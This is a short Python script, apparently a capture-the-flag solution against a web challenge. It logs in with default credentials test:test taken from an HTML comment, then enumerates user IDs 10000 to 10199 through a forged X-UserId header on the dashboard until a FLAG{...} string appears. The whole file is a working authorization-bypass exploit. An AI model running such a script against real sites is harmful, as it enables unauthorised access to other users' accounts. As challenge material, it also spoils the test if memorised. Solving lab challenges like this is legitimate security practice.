import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
# default creds test:test from HTML comment on login page
op.open(base + '/password/test', urllib.parse.urlencode({'password': 'test'}).encode()).read()
for uid in range(10000, 10200):
    req = urllib.request.Request(base + '/dashboard', headers={'X-UserId': str(uid)})
    try:
        body = op.open(req).read().decode(errors='replace')
    except urllib.error.HTTPError:
        continue
    m = re.search(r'FLAG\{[^}]+\}', body)
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
